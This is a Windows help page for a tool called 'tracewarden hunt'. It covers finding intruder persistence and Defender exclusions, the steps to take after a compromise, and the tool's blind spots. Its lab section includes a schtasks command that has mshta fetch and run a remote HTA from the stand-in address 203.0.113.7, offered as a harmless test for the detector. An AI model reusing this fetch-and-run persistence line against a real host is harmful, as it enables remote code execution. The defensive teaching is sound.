# Is someone already inside, on Windows?

For `tracewarden hunt` (TW-AUD-005) on Windows.

## What happened

Alerts say what happens from now on. The hunt looks for what was left before: something that starts by itself and fetches a program, an account that no list shows, an antivirus that was told to look away.
Each sign says when it is honest, and many are.

**One sign alone** is most often a tool of yours. Look at what it names, without opening it, in a PowerShell of an administrator:

```powershell
Get-Item 'FILE' | Format-List FullName, *Time*, Length       # when did it come?
Get-AuthenticodeSignature 'FILE' | Format-List Status, SignerCertificate
Get-ScheduledTask -TaskName NAME | Select-Object -ExpandProperty Actions
sc.exe qc NAME                                               # what a service runs
Get-CimInstance Win32_Process -Filter 'ProcessId = PID' | Format-List Name, CommandLine, CreationDate
```

**Several signs, or one that is never honest** (a hidden task, a program that passes for `svchost.exe`, a login screen that opens a command line): do this, in this order.

1. **Cut the network**, cable and Wi-Fi. Leave the machine on: what is in its memory is lost otherwise.
2. **Change your passwords from another device**, mail first, since it resets the others. Close the sessions that are open everywhere: thieves take the cookies of browsers, which open a site without a password.
   Revoke the tokens of GitHub, of npm or of a cloud.
3. **Keep what you found**: `tracewarden hunt --all --json > hunt.json`, on a USB stick.
4. **Scan it from outside**: in Windows Security, Virus & threat protection, Scan options, Microsoft Defender Antivirus (offline scan). It restarts and looks before Windows does.
5. **Install Windows again**, from a USB stick made on another machine, and erase the disk. *Reset this PC* uses what is on it: it is not enough here.
6. Bring back your documents, not your programs.

What the list *STARTS BY ITSELF* shows is no sign. Only you can say whether you know each one: do it once, and what comes later stands out. What nobody signed comes first, with
Tracewarden, which is not signed yet.

## How the attack works

On a PC, most intruders are thieves of passwords. They come with a cracked game, a false update or a command that a page asks you to paste. Many take everything in a minute and leave. The others stay:

- **come back** after a restart ([TA0003](https://attack.mitre.org/tactics/TA0003/)): a `Run` key, a task, a service, or a rarer place such as WMI
  ([T1546.003](https://attack.mitre.org/techniques/T1546/003/));
- **not be seen** ([TA0005](https://attack.mitre.org/tactics/TA0005/)): the name of a part of Windows ([T1036.005](https://attack.mitre.org/techniques/T1036/005/)), or a folder that Defender was told not
  to look at ([T1562.001](https://attack.mitre.org/techniques/T1562/001/)).

**In real life:** in 2022, Microsoft told how the group Hafnium hid its tasks with a program called Tarrask: it removed from the registry the right to read them, and Windows went on running what it no
longer listed.

## How to defend

- Run `tracewarden hunt` once now, in a terminal of an administrator, then after anything odd. It takes less than a minute.
- Use an ordinary account every day. Without the rights of an administrator, most of these places are closed.
- Never paste a command that a page gives you into the window *Run* or into PowerShell to "prove that you are human".

**What Tracewarden does:** it reads the registry, the tasks and the files that start something, and asks Windows what runs and who signed it. It changes nothing and sends nothing.

**What it does not see:**

- a program signed by someone that Windows trusts: it is in the list, and not a sign. Some certificates are stolen;
- a library put beside an honest program, which loads it ([T1574](https://attack.mitre.org/techniques/T1574/)), and what is only in the memory of another program;
- a rootkit that lies to every program: the offline scan sees better;
- the settings of someone whose session is closed, extensions of a browser, the firmware.

## Try it in a lab

Nothing here does harm. `203.0.113.7` belongs to nobody, and the task is removed before its time:

```powershell
schtasks /create /tn tw-lab /tr "mshta http://203.0.113.7/a.hta" /sc once /st 23:59 /f
tracewarden hunt
schtasks /delete /tn tw-lab /f
```

Defender may stop the first line: it knows this one too.

## Go further

- [Autoruns](https://learn.microsoft.com/sysinternals/downloads/autoruns), by Microsoft: every place where something can start, more than here. Hide what Microsoft signed, and read the rest
- [Microsoft on Tarrask](https://www.microsoft.com/security/blog/2022/04/12/tarrask-malware-uses-scheduled-tasks-for-defense-evasion/)
- `tracewarden learn windows-persistence` and `tracewarden learn windows-protection`
- `docs/adr/0042-hunting-on-windows.md`: what is looked at, what is not, and why
